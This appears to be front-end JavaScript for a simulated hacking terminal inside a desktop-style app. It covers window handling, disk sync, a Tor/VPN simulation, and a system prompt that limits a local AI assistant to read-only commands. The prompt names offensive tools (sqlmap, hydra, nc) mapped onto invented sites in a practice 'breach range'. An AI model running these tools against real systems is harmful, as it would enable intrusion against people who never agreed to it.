  /* one line in the engagement's own banner: whether 🎯 Target help exists here, and when it does not, why */
  function targetHelpLine() {
    return targetHelpReady()
      ? 'Type guide for the walkthrough · help for the range commands · exit leaves the range · 🎯 Target help is in the toolbar.'
      : 'Type guide for the walkthrough · help for the range commands · exit leaves the range.\n' +
      '🎯 Target help is switched off on this ' + (targetTierNow() || 'hard') + ' target — the hardest tiers are worked out with status, hint, loot and guide.';
  }

  function close() {
    if (!wrap) return;
    if (interactiveDialog) interactiveDialog.close();
    if (pcBusy) killPcCommand();
    if (timer) clearInterval(timer);
    if (userTimer) clearInterval(userTimer);
    userTimer = null;
    timer = null; known = new Map(); sig = ''; syncing = false;
    try { tabComplete && tabComplete.destroy && tabComplete.destroy(); } catch (e) { }
    try { const m = sandboxMedia(); m && m.closeViewer && m.closeViewer(); } catch (e) { }
    tabComplete = null;
    try { mcode && mcode.close && mcode.close(); } catch (e) { }
    try { manual && manual.close && manual.close(); } catch (e) { }
    manual = null;
    mcode = null; pending.clear(); preloading = false;
    /* the transcript is kept for the next time the shell opens: closing a window must not throw away what you read.
       A screen that is only the starting text (just cleared, or nothing typed yet) is not kept — it is made afresh. */
    savedLines = screenCleared || !lines.length ? null : lines.slice(-MAX_SCROLLBACK);
    screenCleared = false;
    wrap.remove(); wrap = panel = out = inp = promptEl = null; room = null; repl = null; lines = []; busy = false; maxed = false; minimized = false; staged.clear();
    document.removeEventListener('keydown', onDocKey, true);
    document.removeEventListener('focus', syncFromDisk);
    window.removeEventListener('resize', clampGeometry);
  }

  /* ---- keeping the shell in step with the disk ---------------------------------------------------------------- */
  /* only a signature is polled: walking ten thousand paths must not mean shipping a megabyte of JSON every few seconds */
  async function currentSig() {
    try {
      const r = await fetch(API + 'shell?brief=1', { cache: 'no-store' });
      const d = await r.json();
      return d && d.sig ? d.sig : '';
    } catch (e) { return ''; }
  }

  async function metaList() {
    try {
      const r = await fetch(API + 'shell?meta=1', { cache: 'no-store' });
      const d = await r.json();
      return Array.isArray(d && d.files) ? d.files : null;
    } catch (e) { return null; }
  }

  function formatFileDelta(added, modified, removed) {
    const parts = [];
    if (added.length) parts.push(added.length + ' added');
    if (modified.length) parts.push(modified.length + ' modified');
    if (removed.length) parts.push(removed.length + ' removed');
    const items = [
      ...added.map(p => '+' + p),
      ...modified.map(p => '~' + p),
      ...removed.map(p => '-' + p)
    ];
    const shown = items.slice(0, 5).join(', ');
    const extra = items.length > 5 ? ' (+' + (items.length - 5) + ' more)' : '';
    return parts.join(', ') + (shown ? ': ' + shown + extra : '');
  }

  /* pull in anything another window, the editor, a build, or the PC itself changed while this shell was open:
     - Sandbox mode: completely isolated (no real disk/PC notices)
     - App only mode: reports changes to the app (added, modified & removed files) and refreshes them
     - Whole PC mode: reports all PC updates (watched PC folders + cwd, drives, network, OS & app changes) */
  async function syncFromDisk() {
    if (scopeMode === 'sandbox') return;
    if (busy || pcBusy || syncing) return;
    if (scopeMode === 'app' && !room) return;
    if (scopeMode === 'app' && Date.now() < quietUntil) return;   /* the change is this shell's own write, already applied */
    syncing = true;
    try {
      let printed = false;

      if (scopeMode === 'pc' && !watchUpdates.pc) return;
      if (scopeMode === 'pc') {
        try {
          const qs = '?since=' + encodeURIComponent(String(pcUpdateSeq)) + (pcCwd ? '&cwd=' + encodeURIComponent(pcCwd) : '');
          const r = await fetch('/api/pcshell/updates' + qs, { cache: 'no-store' });
          const d = await r.json();
          if (d && d.ok) {
            if (typeof d.seq === 'number') pcUpdateSeq = d.seq;
            const list = Array.isArray(d.updates) ? d.updates : [];
            if (list.length) {
              const fileEvents = [];
              const sysEvents = [];
              for (const u of list) {
                if (u.kind === 'file') fileEvents.push(u);
                else sysEvents.push(u);
              }
              for (const u of sysEvents) {
                say('  · PC update — ' + u.summary);
                printed = true;
              }
              if (fileEvents.length) {
                const seen = new Set();
                const unique = [];
                for (const fe of fileEvents) {
                  const p = (fe.detail && fe.detail.path) || fe.summary;
                  if (!seen.has(p)) {
                    seen.add(p);
                    const tag = fe.detail && fe.detail.action === 'removed' ? '-' : '~';
                    unique.push(tag + p);
                  }
                }
                const shown = unique.slice(0, 5).join(', ');
                const extra = unique.length > 5 ? ' (+' + (unique.length - 5) + ' more)' : '';
                say('  · PC updated — ' + unique.length + ' file' + (unique.length === 1 ? '' : 's') + ': ' + shown + extra);
                printed = true;
              }
            }
          }
        } catch (e) { }
      }

      /* App-on-disk delta check: active in App only mode (and also catches deep app edits in Whole PC mode) */
      if (Date.now() >= quietUntil) {
        const next = await currentSig();
        if (next && next !== sig) {
          const list = await metaList();
          if (list) {
            const fresh = new Map(list.filter(f => f.text !== false).map(f => [f.rel, f.at]));
            const added = list.filter(f => f.text !== false && !known.has(f.rel)).map(f => f.rel);
            const modified = list.filter(f => f.text !== false && known.has(f.rel) && known.get(f.rel) !== f.at).map(f => f.rel);
            const gone = [...known.keys()].filter(rel => !fresh.has(rel));
            known = fresh; sig = next;
            if (added.length || modified.length || gone.length) {
              const targetRoom = scopeMode === 'app' ? room : appRoomBackup;
              const changedRels = added.concat(modified).filter(rel => !(rel in overlay.files) && !overlay.removed.includes(rel));
              let refreshed = 0;
              if (targetRoom && changedRels.length) {
                const r = await post('shellfiles', { files: changedRels.slice(0, 200) });
                const incoming = {};
                for (const [rel, text] of Object.entries((r && r.files) || {})) {
                  const key = PREFIX + rel;
                  if (scopeMode === 'app' && snapshot.files[key] === text) continue;
                  incoming[key] = text;
                  if (scopeMode === 'app') snapshot.files[key] = text;
                  refreshed++;
                }
                if (Object.keys(incoming).length) targetRoom.applyFiles(incoming, []);
              }
              const removedKeys = gone.map(rel => PREFIX + rel);
              if (targetRoom && removedKeys.length) {
                const toDrop = scopeMode === 'app' ? removedKeys.filter(key => key in snapshot.files) : removedKeys;
                for (const key of toDrop) {
                  if (scopeMode === 'app') delete snapshot.files[key];
                  refreshed++;
                }
                if (toDrop.length) targetRoom.applyFiles({}, toDrop);
              }
              if (scopeMode === 'app' && refreshed) {
                snapshot = flat(room.snapshot().tree);
                if (watchUpdates.app) {
                  say('  · app changed on disk — ' + formatFileDelta(added, modified, gone));
                  printed = true;
                }
              } else if (scopeMode === 'pc' && watchUpdates.pc) {
                say('  · PC update (app) — ' + formatFileDelta(added, modified, gone));
                printed = true;
              }
            }
          }
        }
      }

      if (printed) {
        paint();
        if (promptEl) promptEl.textContent = promptText();
      }
    } finally { syncing = false; }
  }

  /* ---- the window --------------------------------------------------------------------------------------------- */
  /* moundshell opens as a real window: the title bar drags it, the bottom-right corner resizes it, and the three
     buttons on the title bar minimize, maximize and close it. It still sits above everything else in the app, so
     Ctrl+T shows it over a page, a game, a maximized Cyber Desktop window or a fullscreen terminal. */
  const MIN_W = 320, MIN_H = 220;
  /* keep at least a corner of the title bar on screen, so a dragged window can never be lost */
  function clampGeometry() {
    if (!panel || maxed) return;
    const vw = window.innerWidth, vh = window.innerHeight;
    const w = Math.round(Math.min(Math.max(panel.offsetWidth, Math.min(MIN_W, vw)), vw));
    const h = Math.round(Math.min(Math.max(panel.offsetHeight, Math.min(MIN_H, vh)), vh));
    const keep = Math.min(140, w);
    const x = Math.min(Math.max(parseFloat(panel.style.left) || 0, keep - w), vw - keep);
    const y = Math.min(Math.max(parseFloat(panel.style.top) || 0, 0), Math.max(0, vh - 34));
    panel.style.width = w + 'px';
    panel.style.height = h + 'px';
    panel.style.left = Math.round(x) + 'px';
    panel.style.top = Math.round(y) + 'px';
  }
  function placeShell() {
    if (!panel) return;
    const vw = window.innerWidth, vh = window.innerHeight;
    const w = Math.round(Math.min(1180, Math.max(Math.min(MIN_W, vw), vw * .9)));
    const h = Math.round(Math.min(820, Math.max(Math.min(MIN_H, vh), vh * .82)));
    panel.style.width = w + 'px';
    panel.style.height = h + 'px';
    panel.style.left = Math.round((vw - w) / 2) + 'px';
    panel.style.top = Math.round((vh - h) / 2) + 'px';
  }
  function bindDrag(bar) {
    if (!bar) return;
    bar.addEventListener('pointerdown', e => {
      if (maxed || minimized || e.button !== 0 || e.target.closest('button, input, label, a, select')) return;
      e.preventDefault();
      const startX = e.clientX, startY = e.clientY;
      const left = parseFloat(panel.style.left) || 0, top = parseFloat(panel.style.top) || 0;
      bar.classList.add('aeshell-grabbing');
      try { bar.setPointerCapture(e.pointerId); } catch (err) { }
      const move = ev => {
        panel.style.left = Math.round(left + ev.clientX - startX) + 'px';
        panel.style.top = Math.round(top + ev.clientY - startY) + 'px';
        clampGeometry();
      };
      const end = () => {
        bar.classList.remove('aeshell-grabbing');
        bar.removeEventListener('pointermove', move);
        bar.removeEventListener('pointerup', end);
        bar.removeEventListener('pointercancel', end);
      };
      bar.addEventListener('pointermove', move);
      bar.addEventListener('pointerup', end);
      bar.addEventListener('pointercancel', end);
    });
  }
  function bindResize(handle) {
    if (!handle) return;
    handle.addEventListener('pointerdown', e => {
      if (maxed || minimized || e.button !== 0) return;
      e.preventDefault();
      const startX = e.clientX, startY = e.clientY;
      const w0 = panel.offsetWidth, h0 = panel.offsetHeight;
      const left = Math.max(0, parseFloat(panel.style.left) || 0);
      const top = Math.max(0, parseFloat(panel.style.top) || 0);
      try { handle.setPointerCapture(e.pointerId); } catch (err) { }
      const move = ev => {
        const w = Math.min(Math.max(MIN_W, w0 + ev.clientX - startX), window.innerWidth - left);
        const h = Math.min(Math.max(MIN_H, h0 + ev.clientY - startY), window.innerHeight - top);
        panel.style.width = Math.round(w) + 'px';
        panel.style.height = Math.round(h) + 'px';
      };
      const end = () => {
        handle.removeEventListener('pointermove', move);
        handle.removeEventListener('pointerup', end);
        handle.removeEventListener('pointercancel', end);
      };
      handle.addEventListener('pointermove', move);
      handle.addEventListener('pointerup', end);
      handle.addEventListener('pointercancel', end);
    });
  }
  function toggleMax() {
    if (!panel) return;
    maxed = panel.classList.toggle('aeshell-max');
    const btn = panel.querySelector('[data-aeshell="max"]');
    if (btn) {
      btn.textContent = maxed ? '❐' : '□';
      btn.title = maxed ? 'Restore the window' : 'Maximize';
      btn.setAttribute('aria-label', maxed ? 'Restore the window' : 'Maximize');
      btn.setAttribute('aria-pressed', String(maxed));
    }
    if (!maxed) clampGeometry();
    if (inp) inp.focus();
  }
  /* minimizing keeps the session: the transcript, mcode, an open breach range and the VM sign-in all wait here until
     the shell is brought back, exactly like minimizing any other window */
  function minimize() {
    if (!wrap) return;
    try { tabComplete && tabComplete.close && tabComplete.close(); } catch (e) { }
    minimized = true;
    wrap.hidden = true;
    if (typeof A !== 'undefined' && A.toast) A.toast('moundshell minimized — Ctrl+T brings it back.', 3500);
  }
  function restore() {
    if (!wrap) return;
    minimized = false;
    wrap.hidden = false;
    if (inp) inp.focus();
  }

  function onDocKey(e) {
    if (!wrap || minimized || interactiveDialog) return;
    /* Ctrl+C interrupts a running Whole-PC command or mcode turn (unless text is selected to copy) */
    if (e.ctrlKey && !e.altKey && !e.metaKey && String(e.key).toLowerCase() === 'c') {
      const sel = window.getSelection ? String(window.getSelection()) : '';
      if (!sel && pcBusy && killPcCommand()) {
        e.preventDefault(); e.stopPropagation();
        return;
      }
      if (!sel && mcode && mcode.interrupt && ((mcode.busy && mcode.busy()) || (mcode.whipping && mcode.whipping())) && mcode.interrupt()) {
        e.preventDefault(); e.stopPropagation();
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return;
      }
    }
    if (e.key !== 'Escape') return;
    /* close an open Tab completion menu before anything else */
    if (tabComplete && tabComplete.isOpen && tabComplete.isOpen()) {
      e.preventDefault(); e.stopPropagation();
      tabComplete.close();
      return;
    }
    /* the help window has its own Escape: it closes itself, not the shell behind it */
    if (document.querySelector('dialog.tpg-manual[open]')) return;
    /* an open arrow-key list takes Escape first: it closes the list, not the whole shell */
    if (mcode && mcode.picking && mcode.picking()) {
      e.preventDefault(); e.stopPropagation();
      mcode.key('Escape');
      return;
    }
    e.preventDefault(); e.stopPropagation();
    if (maxed) toggleMax(); else close();
  }

  /* ---- the mcode harness -------------------------------------------------------------------------------------- */
  /* The harness must talk with the same model the user is driving in real Moundshroud Code (mcode). When mcode has
     no session yet it uses the model chosen as the app's main Chat bot. Only local models can serve this shell. */
  async function mcodeModel() {
    /* the model the user is driving in Chat — the last one they picked there — is what they mean by "my model", so it
       comes first: a stale mcode session must never pull the shell onto a model the user is not using */
    try {
      const base = (typeof A !== 'undefined') ? A.ai : null;
      const picked = base && base.localModel ? await base.localModel() : '';
      if (picked) return picked;
    } catch (e) { }
    try {
      const r = await fetch('/api/harness/sessions', { cache: 'no-store' });
      if (r.ok) {
        const d = await r.json();
        /* newest first: the top record is mcode's latest conversation. Agents & Swarm runs live in temp
           folders, so they are not the model the user has open in mcode. */
        const pick = ((d && Array.isArray(d.sessions)) ? d.sessions : []).find(s => s && s.model &&
          !/mcode-swarm/i.test(String(s.dir || '')) && !/[\\/]Temp[\\/]/i.test(String(s.dir || '')));
        if (pick) return String(pick.model);
      }
    } catch (e) { }
    try {
      const pick = (typeof A !== 'undefined' && A.modelOrder && A.modelOrder.get) ? A.modelOrder.get() : '';
      if (pick && !/^(?:free-|claude-)|(?:^|[-:])cloud$/i.test(pick)) return pick;
    } catch (e) { }
    return '';
  }
  /* A thin wrapper over A.ai whose localModel() prefers mcode's model, then Chat's, then the usual fallback. */
  function service() {
    const base = typeof A !== 'undefined' ? A.ai : null;
    if (!base) return base;
    return Object.assign({}, base, {
      localModel: async () => {
        const wanted = await mcodeModel();
        if (wanted) return wanted;
        return base.localModel ? await base.localModel() : '';
      }
    });
  }
  /* ---- /chat: a read-only look through this app -------------------------------------------------------------- */
  /* mcode in /chat may not take a step, so it is handed facts instead: a name in the question is matched against every
     path in the tree, and a search-shaped question is grepped in the text that has arrived. Everything here only reads. */
  const SKIP_WORDS = new Set(('a an the and or of in on at to for from with about into is are was were be been am do does did ' +
    'can could would should will shall may might must have has had i you he she it we they me my your our their his her ' +
    'this that these those what which where when who why how please tell show find search look give get make made path ' +
    'paths file files folder folders directory directories app apps moundshroud code source contain contains containing ' +
    'inside located use used using command commands bash terminal shell moundshell mcode list all any some there here ' +
    'explain describe work works call called define defined something anything thing help need want').split(/\s+/));
  const SEARCHY = /\b(?:find|where|which\s+file|search|looking\s+for|grep|path|defined|referenced|used|file|files|module|function|implement|located|contain)\b/i;
  function lookupWords(text) {
    return String(text || '').replace(/[."'\u2018\u2019\u201c\u201d()\[\]{},;:!?]/g, ' ').split(/\s+/)
      .map(word => word.replace(/^[./~]+/, '').replace(/[./]+$/, ''))
      .filter(word => word.length > 1 && word.length < 80 && !SKIP_WORDS.has(word.toLowerCase()));
  }
  /* every file (or folder) in the tree that answers to this word, shortest path first */
  function lookupPaths(word) {
    const want = word.toLowerCase(), files = [], dirs = [];
    if (!want) return { files, dirs };
    for (const key of Object.keys(snapshot.files)) {
      const rel = strip(key), low = rel.toLowerCase(), base = low.split('/').pop();
      if (low === want || low.endsWith('/' + want) || (/[./]/.test(word) && low.includes(want)) ||
        (want.length > 3 && (base === want + '.js' || base === want + '.html' || base === want + '.css'))) files.push(rel);
    }
    if (!files.length && appDirs.has(want)) dirs.push(want);
    return { files: files.sort((a, b) => a.split('/').length - b.split('/').length || a.length - b.length).slice(0, 6), dirs };
  }
  function lookupLines(rel, n) {
    const text = snapshot.files[PREFIX + rel];
    if (typeof text !== 'string' || !text) return '';
    return String(text).split('\n').slice(0, n).map(line => '    ' + line.slice(0, 160)).join('\n');
  }
  /* What /chat is told it can do here. It sees the app through the search results it is handed; it never runs a step. */
  const CHAT_BRIEF = [
    'You are mcode in the Moundshroud app shell (moundshell), a bash terminal running inside this browser whose only disk is the Moundshroud app itself, mounted at ~/app.',
    'Answer any question the user asks about bash/Linux, about the files of this app, and about the simulated breach range in this shell, briefly and in plain words.',
    'The real computer this app runs on is not visible from here: only ~/app exists.',
    'SEARCH RESULTS come from a real read-only search of this shell. When they are given, answer from them, name the full path relative to ~/app (for example web/js/core.js), and never invent a file or a path.',
    'If the search found nothing, say so plainly instead of guessing a path.',
    'WHAT THIS TERMINAL HAS DONE is attached to every message: the shell you are talking to, and the last commands typed here with the first line each answered. It is live, not remembered, and it survives /new and a cleared screen — treat it as the true state of the session, and say plainly when the terminal has not run anything yet.',
    'You can look at this shell before answering: reply with one RUN: <command> line, and only read-only commands (ls, cat, head, tail, grep, find, wc, pwd, git status/log/diff, targets, leaked, nmap, whatweb, curl without saving, status, hint, guide) are ever run — anything that would write, create, delete, build, install or start something is refused, so never plan work here: for that, say to use /code <task>.',
    'This shell maps every web, recon, and security command (curl, wget, ping, dig, nslookup, host, whois, traceroute, nmap, masscan, whatweb, nikto, gobuster, ffuf, dirb, sqlmap, hydra, wpscan, openssl, nc, ssh, lynx, subfinder, tshark, searchsploit, tool, paths, browser, virus, breach, guide) to EVERY website in the Cyber Desktop browser — including all generated fake websites, every site that may carry an injected script (which site is never announced: find it with `virus scan <site>`, nikto, whatweb or gobuster; `virus clean` ends the pop-ups), Cyber Mail phishing sites, custom domains, `search.moundshroud.example`, offline libraries, and `current` (the open browser tab). MoundHub (moundhub.com) is your own repository store and is deliberately not a target. Answer questions about it freely, and be clear that every host, account, file and flag is invented, no socket is opened, and nothing outside this app is reachable.'
  ].join(' ');
  async function appLookup(question) {
    if (!room) return null;
    const words = lookupWords(question), facts = [], shown = [];
    for (const word of words.slice(0, 6)) {
      const hit = lookupPaths(word);
      if (!hit.files.length && !hit.dirs.length) continue;
      if (hit.dirs.length) {
        const inside = Object.keys(snapshot.files).map(strip).filter(rel => rel.startsWith(hit.dirs[0] + '/'));
        facts.push('Folder ~/app/' + hit.dirs[0] + '/ holds ' + inside.length + ' files, for example:\n' +
          inside.slice(0, 10).map(rel => '  ' + rel).join('\n'));
        shown.push(hit.dirs[0] + '/');
      }
      if (hit.files.length) {
        facts.push('Paths matching "' + word + '" (relative to ~/app):\n' + hit.files.map(rel => {
          const text = snapshot.files[PREFIX + rel];
          const lines = lookupLines(rel, 2);
          return '  ' + rel + '  (' + (typeof text === 'string' && text ? fmtBytes(text.length) : 'contents still loading') + ')' +
            (lines ? '\n' + lines : '');
        }).join('\n'));
        for (const rel of hit.files) shown.push(rel);
      }
      if (shown.length >= 8) break;
    }
    let searched = '';
    if (!facts.length && SEARCHY.test(String(question || ''))) {
      /* no file by that name: search the text that has arrived, so "where is X used" still gets a path and a line.
         This is plain JavaScript over the tree in memory — no command is run, so /chat can never change anything. */
      const term = words.filter(word => word.length >= 4).sort((a, b) => b.length - a.length)[0] || '';
      const safe = term.replace(/[^A-Za-z0-9_./-]/g, '').replace(/^-+/, '');
      if (safe) {
        searched = safe;
        const re = new RegExp(safe.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i');
        const hits = [];
        for (const key of Object.keys(snapshot.files)) {
          const text = snapshot.files[key];
          if (typeof text !== 'string' || !text || text.length > 1.5e6) continue;
          const at = text.search(re);
          if (at < 0) continue;
          const line = text.slice(text.lastIndexOf('\n', at) + 1).split('\n')[0];
          hits.push(strip(key) + ':' + text.slice(0, at).split('\n').length + ':' + line.trim().slice(0, 200));
          if (hits.length >= 20) break;
        }
        if (hits.length) {
          facts.push('Lines containing "' + safe + '" (path:line:text):\n' + hits.map(line => '  ' + line).join('\n'));
          for (const line of hits) shown.push(line.split(':')[0]);
        }
      }
    }
    if (!facts.length) return null;
    const loading = pending.size;
    const context = facts.join('\n\n') +
      (loading ? '\n\n(' + loading + ' files are still loading into this shell, so these results may be incomplete.)' : '');
    const uniq = [...new Set(shown)].filter(Boolean);
    const note = uniq.length ? 'In this shell: ' + uniq.slice(0, 6).join(', ') + (uniq.length > 6 ? ' …' : '')
      : 'Searched this shell for "' + searched + '" and found no path yet';
    return { note, context };
  }

  /* A message only counts as pointing mcode at the engagement when it names the range, a target or a tool. The range's
     next-step hint is only handed over then: on every line it turned a passing remark into an order to solve it. */
  const POINTS_AT_RANGE = /\b(?:range|target|targets|breach|engagement|scan|nmap|gobuster|nikto|whatweb|sqlmap|curl|wget|exploit|enum|loot|flag|objective|attack|penetrat|hint|continue|carry\s+on|keep\s+going|go\s+on|proceed|resume|next\s+step|what\s+next)\b|https?:\/\/|[\w-]+\.(?:com|net|org|io|dev|local)\b/i;
  const briefCut = (text, n) => {
    const t = String(text == null ? '' : text).replace(/\s+/g, ' ').trim();
    return t.length > n ? t.slice(0, n - 1) + '\u2026' : t;
  };
  /* The terminal's own history, one block per command with the first line it answered. Read from the session log rather
     than from the screen, so a clear, Ctrl+L or /new never makes mcode forget what has already been run here — in /chat
     and /code alike. */
  function transcriptBrief(count = 8) {
    const blocks = [];
    for (const line of sessionLog) {
      if (line.k === 'cmd') blocks.push({ cmd: line.t, out: [] });
      else if (blocks.length && line.t && line.t.trim()) blocks[blocks.length - 1].out.push(line.t);
    }
    const runs = blocks.filter(b => b.cmd).slice(-count);
    if (!runs.length) return '';
    const out = ['Recently typed in this terminal (newest last):'];
    for (const b of runs) {
      const first = b.out.find(x => String(x).trim());
      out.push('  ' + briefCut(b.cmd, 150) + (first ? '\n      \u2192 ' + briefCut(first, 160) : ''));
    }
    return out.join('\n');
  }
  /* Outside a range mcode still gets this shell's own state: which shell it is talking to, where it is, and what has
     just been run. Inside one, rangeBrief adds the breach stage on top of the same transcript. */
  function shellBrief() {
    let where = scopeMode === 'pc' ? (pcCwd || 'PC home') : (isWinFamily() ? 'C:\\app' : '~/app');
    if (scopeMode === 'app') {
      try {
        const parts = cwdParts();
        where = isWinFamily()
          ? 'C:\\app' + (parts.length ? '\\' + parts.join('\\') : '')
          : '~/app' + (parts.length ? '/' + parts.join('/') : '');
      } catch (e) { }
    }
    const kind = pcSession
      ? 'a leaked PC\u2019s own shell (' + pcSession.pc.hostname + ')'
      : shellDisplayName() + (scopeMode === 'pc' ? ' on the user\u2019s whole PC' : ' in the app shell');
    const out = ['SHELL · ' + kind + ' · cwd ' + where + (breach ? ' · inside a range' : '')];
    const transcript = transcriptBrief();
    if (transcript) out.push(transcript);
    return out.join('\n').slice(0, 3000);
  }
  /* What mcode is told about an open range on every turn: the target and its floor, which objectives are ticked,
     whether a session is open, and the last commands this terminal ran with the first line each answered. Without it
     a turn began mid-engagement with no idea which stage the breach was at, and the terminal's own history had to be
     guessed from the last few lines. Everything here is read from the live range, never remembered. */
  function rangeBrief() {
    if (!breach) return '';
    let s = null;
    try { s = breach.snapshot ? breach.snapshot() : null; } catch (e) { s = null; }
    if (!s) return '';
    const cut = briefCut;
    const objs = Array.isArray(s.objectives) ? s.objectives : [];
    const ticked = objs.filter(obj => obj.done).length;
    const out = ['BREACH RANGE · ' + (s.brand || 'target') + ' · ' + (s.host || '') + (s.ip ? ' (' + s.ip + ')' : '') +
      ' · floor ' + (s.depth || 1) + (s.difficulty ? ' · ' + s.difficulty : ''),
    'Stage: ' + ticked + '/' + objs.length + ' objectives ticked · ' + (s.rooted ? 'root already obtained' : 'root not obtained yet') +
      (s.remote ? ' · a webshell/ssh session is open right now (exit leaves it)' : ' · at the web app, no session open')];
    if (objs.length) {
      out.push('Objectives:');
      objs.forEach((obj, i) => out.push('  ' + (obj.done ? '[x] ' : '[ ] ') + (i + 1) + '. ' + cut(obj.text, 120)));
    }
    /* the transcript, one block per command: what has already been tried here and what it answered */
    const transcript = transcriptBrief();
    if (transcript) out.push(transcript);
    return out.join('\n').slice(0, 3000);
  }
  /* What /code is told this shell can run, read from the two places that really decide it: the bash room's command
     table and the moundshell's own command catalogue. Because it is read from the live tables, the list can never
     drift from what actually works here — mcode never has to guess at a command, or invent one that does not exist. */
  const PC_COMMANDS = 'ls · cd · pwd · cat · head · tail · grep · find · wc · whoami · id · ps · env · ip a · ss · sudo -l · help · exit';
  let commandCache = { room: null, text: '' };

  /* ---- Tor and the fake VPN, from the shell ---------------------------------------------------------------------------------------------- */
  /* The Browser and this shell share one piece of state (A.tor), so whatever mode the page is in, the shell answers for it:
     `ip a` shows the tunnel, a public-IP lookup returns the exit address, and an .onion only resolves inside a circuit. */
  const netOnionOf = raw => { const m = /\.onion\b/i.test(String(raw || '')); return m; };
  function netCommand(line) {
    const t = A.tor;
    const words = String(line || '').trim().split(/\s+/);
    const cmd = String(words.shift() || '').toLowerCase();
    const arg = (words[0] || '').toLowerCase();
    if (!t) return 'tor: the network simulation is not loaded in this page.';
    if (cmd === 'tor') {
      if (arg === 'on' || arg === 'start' || arg === 'connect') { t.setOn(true); return 'tor: circuit up.\n' + t.line(); }
      if (arg === 'off' || arg === 'stop' || arg === 'disconnect') { t.off(); return 'tor: circuit closed. Traffic leaves this PC directly from ' + t.homeIp() + '.'; }
      if (arg === 'newid' || arg === 'identity' || arg === 'newidentity') { t.newIdentity(); return 'tor: new identity. Three new relays, and any site that knew you does not.\n' + t.line(); }
      if (arg === 'circuit' || arg === 'newcircuit' || arg === 'new' || arg === 'rotate') { t.newCircuit(); return 'tor: new circuit (same identity, new relays).\n' + t.line(); }
      if (arg === 'gov' || arg === 'agencies' || arg === 'police') {
        const list = A.cyberDark ? A.cyberDark.agencies() : [];
        return ['GOVERNMENT & POLICE HIDDEN SERVICES · ' + list.length + ' portals', ''].concat(
          list.map(s => '  ' + (s.host + '                          ').slice(0, 26) + s.brand)).join('\n') +
          '\n\nOpen one with: tor open cai-intel.onion   ·   these are invented agencies in the Cyber Desktop; no portal exists.';
      }
      if (arg === 'sites' || arg === 'list' || arg === 'search') {
        const q = words.slice(1).join(' ').trim();
        const list = A.cyberDark ? A.cyberDark.search(q) : [];
        const show = list.slice(0, 24);
        return ['ONION SERVICES' + (q ? ' matching "' + q + '"' : '') + ' · ' + list.length + ' known, ' + (A.cyberDark ? A.cyberDark.count() : 0) + ' in the index', ''].concat(
          show.map(s => '  ' + (s.host + '                                 ').slice(0, 34) + (s.gov ? '[gov] ' : '') + s.brand + ' · ' + s.kind)).join('\n') +
          (list.length > show.length ? '\n  … and ' + (list.length - show.length) + ' more (tor sites <word>)' : '') +
          '\n\n  tor open <host> opens one in the Browser · tor more mints a fresh page of services';
      }
      if (arg === 'wiki' || arg === 'hiddenwiki' || arg === 'hidden-wiki') {
        const w = A.hiddenWiki ? A.hiddenWiki.site : null;
        if (!w) return 'tor: the Hidden Wiki is not loaded in this page.';
        const url = 'https://' + w.host + '/';
        try { if (A.lib && A.lib.openUrl) { A.lib.openUrl(url, 'The Hidden Wiki'); return 'tor: opening the Hidden Wiki in the Browser — ' + (A.hiddenWiki.count ? A.hiddenWiki.count() : '?') + ' services and ' + (A.hiddenWiki.leaks ? A.hiddenWiki.leaks().length : '?') + ' leak archives.'; } } catch (e) { }
        return 'tor: the Hidden Wiki is at ' + url + ' — open it from the dark web tab or with browser open ' + w.host;
      }
      if (arg === 'more') { const made = A.cyberDark ? A.cyberDark.more(12) : []; return 'tor: ' + made.length + ' more services listed (the index never runs out).\n' + made.map(s => '  ' + s.host + ' · ' + s.brand + ' · ' + s.tier).join('\n'); }
      if (arg === 'open' || arg === 'visit') {
        const host = (words[1] || '').trim().replace(/^https?:\/\//, '').replace(/\/.*$/, '');
        if (!host) return 'usage: tor open <onion host|name>';
        const url = 'https://' + (/\.[a-z]{2,}$/i.test(host) ? host : host + '.onion') + '/';
        try {
          if (A.lib && A.lib.openUrl) { A.lib.openUrl(url, ''); return 'tor: opening ' + url + ' in the Browser — its toolbar turns into Tor on the way in.'; }
        } catch (e) { }
        return 'tor: the Browser is not available in this page; the address is ' + url;
      }
      if (arg === 'check') {
        const host = (words[1] || '').trim();
        if (!host) return 'usage: tor check <onion host|url>';
        const site = A.cyberDark ? A.cyberDark.find(host.replace(/^https?:\/\//, '').split('/')[0]) : null;
        if (!site) return 'tor: ' + host + ': not an onion address this index knows';
        return 'tor: ' + site.host + ' answered' + (t.on ? '' : ' only because the simulation answered for it — there is no circuit') + '\n' +
          '  ' + site.brand + ' · ' + site.kind + ' · ' + (site.tier || 'hand-written') + ' page' +
          (site.gov ? ' · government portal' : '') + '\n  served by: ' + (t.on ? 'exit relay ' + t.exitIp() : 'this page (no Tor circuit)');
      }
      const v = t.vpn;
      return [
        'TOR · ' + (t.on ? 'circuit up' : 'not connected'),
        '',
        t.on ? '  guard   ' + t.hops()[0].flag + ' ' + t.hops()[0].ip + '  ' + t.hops()[0].city + '   ' + t.hops()[0].nick + '   ' + t.hops()[0].ms + ' ms'
          : '  no circuit: traffic leaves this PC from ' + t.homeIp(),
        t.on ? '  middle  ' + t.hops()[1].flag + ' ' + t.hops()[1].ip + '  ' + t.hops()[1].city + '   ' + t.hops()[1].nick + '   ' + t.hops()[1].ms + ' ms' : '',
        t.on ? '  exit    ' + t.hops()[2].flag + ' ' + t.hops()[2].ip + '  ' + t.hops()[2].city + '   ' + t.hops()[2].nick + '   ' + t.hops()[2].ms + ' ms' : '',
        '',
        '  public address: ' + t.publicIp() + (v.on ? '  (the VPN\u2019s exit, not a Tor relay)' : t.on ? '  (the exit relay)' : ''),
        '  onion services known: ' + (A.cyberDark ? A.cyberDark.count() : 0) + '  ·  government portals: ' + (A.cyberDark ? A.cyberDark.agencies().length : 0),
        '',
        '  tor on | off | circuit | newid | sites [q] | gov | wiki | more | check <host> | open <host>'
      ].filter(x => x !== '').join('\n');
    }
    /* vpn */
    if (arg === 'on' || arg === 'up' || arg === 'connect') {
      const target = (words[1] || '').trim();
      if (target && /^[A-Za-z]{2}$/.test(target)) { const v = t.setCountry(target); return v ? 'vpn: on · ' + v.provider.name + ' · ' + v.city + ' (' + v.cc + ') · public address ' + v.ip : 'vpn: no exit in ' + target; }
      if (target) { const v = t.setProvider(target); return v ? 'vpn: on through ' + v.provider.name + ' · ' + v.city + ' (' + v.cc + ') · public address ' + v.ip : 'vpn: no provider called ' + target; }
      const v = t.vpnOn(); return 'vpn: on · ' + v.provider.name + ' · ' + v.city + ' (' + v.cc + ') · public address ' + v.ip;
    }
